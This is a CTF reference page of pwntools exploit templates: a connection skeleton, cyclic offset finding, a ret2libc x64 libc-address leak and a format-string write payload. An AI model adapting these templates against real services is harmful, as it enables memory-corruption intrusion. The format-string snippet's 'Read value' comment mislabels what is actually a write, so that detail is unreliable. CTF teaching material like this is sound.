---
title: "Pwntools Recipes & Templates"
category: "Pwn_Binary"
tags: ["pwntools","python","template","exploit"]
tools: ["pwntools","gdb"]
last_updated: "2026-05-18"
---

# Pwntools Recipes & Templates

## Vulnerability Overview
Quick-start templates for common pwntools patterns.

## Basic Connection Template
```python
from pwn import *

# Swap between local/remote easily
LOCAL = True
BINARY = './vuln'
elf  = context.binary = ELF(BINARY)
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')  # adjust path

if LOCAL:
    p = process(BINARY)
    # gdb.attach(p, 'b *main+123\nc')
else:
    p = remote('chall.ctf.com', 1337)

# --- exploit here ---

p.interactive()
```

## Find Offset (cyclic)
```python
from pwn import *
# Generate: cyclic(200)
# Find:     cyclic_find(0x6161616c)   # paste crashed EIP/RIP value
offset = cyclic_find(b'kaaa')
print(f"[*] Offset: {offset}")
```

## ret2libc x64
```python
rop    = ROP(elf)
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
ret     = rop.find_gadget(['ret'])[0]

payload = flat(
    b'A' * offset,
    pop_rdi, elf.got['puts'],
    elf.plt['puts'],
    elf.sym['main']
)
p.sendlineafter(b'> ', payload)
leaked = u64(p.recvline().strip().ljust(8, b'\x00'))
libc.address = leaked - libc.sym['puts']
log.success(f"libc base: {hex(libc.address)}")
```

## Format String — Arbitrary Read/Write
```python
# Read value at address
payload = fmtstr_payload(offset, {addr_to_write: value_to_write})
p.sendline(payload)
```

## CTF Patterns & Notes
- Always check: `checksec ./vuln`
- PIE off → elf.sym works directly
- PIE on  → leak first, set elf.address = leaked_base
